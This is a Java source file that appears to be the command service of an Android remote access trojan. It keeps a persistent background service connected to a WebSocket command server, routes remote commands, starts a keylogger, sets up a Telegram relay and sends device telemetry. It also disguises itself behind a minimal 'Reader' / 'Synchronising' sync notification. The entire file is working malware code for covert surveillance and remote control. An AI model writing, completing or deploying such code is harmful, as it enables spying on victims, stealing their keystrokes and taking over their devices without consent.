package com.reconstruction.rat.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import com.reconstruction.rat.collectors.Keylogger;
import com.reconstruction.rat.config.Prefs;
import com.reconstruction.rat.nativebridge.NativeBridge;
import com.reconstruction.rat.network.Telemetry;
import com.reconstruction.rat.network.TelegramRelay;
import com.reconstruction.rat.network.WsClient;
import com.reconstruction.rat.util.Logx;

import org.json.JSONObject;

public class CommandService extends Service implements WsClient.Listener {

    private static final String CHANNEL_ID = "sync";
    private static final int NOTIFICATION_ID = 0x5A17;

    private static volatile boolean running;

    private WsClient client;
    private CommandRouter router;
    private Keylogger keylogger;
    private Prefs prefs;

    public static void start(Context context) {
        Intent intent = new Intent(context, CommandService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            context.startForegroundService(intent);
        } else {
            context.startService(intent);
        }
    }

    public static boolean isRunning() {
        return running;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        running = true;
        prefs = new Prefs(this);
        keylogger = new Keylogger();
        client = new WsClient(this);
        client.setListener(this);
        router = new CommandRouter(this, client, keylogger);

        NativeBridge.setCommandSink(this::onNativeCommand);
        NativeBridge.startVM(this);

        createChannel();
        startForeground(NOTIFICATION_ID, buildNotification());

        TelegramRelay.configure(this);
        ReportLoop.start(this);

        client.connect();
        Logx.d("command service started");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (client != null && !client.isConnected()) {
            client.connect();
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        if (client != null) {
            client.disconnect();
        }
        Logx.d("command service stopped");
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onCommand(String id, String action, JSONObject params) {
        router.handle(id, action, params);
    }

    @Override
    public void onStateChanged(boolean connected) {
        NativeBridge.setWsConnected(connected);
        if (connected) {
            client.send(com.reconstruction.rat.network.Protocol.event("telemetry",
                    new Telemetry(this).build()));
        }
    }

    private void onNativeCommand(String json) {
        try {
            JSONObject object = new JSONObject(json);
            router.handle(object.optString("id", ""), object.optString("action", ""),
                    object.optJSONObject("params"));
        } catch (Exception e) {
            Logx.e("bad native command: " + json);
        }
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
            return;
        }
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "Sync", NotificationManager.IMPORTANCE_MIN);
        channel.setShowBadge(false);
        NotificationManager manager = getSystemService(NotificationManager.class);
        if (manager != null) {
            manager.createNotificationChannel(channel);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Reader")
                .setContentText("Synchronising")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .build();
    }
}
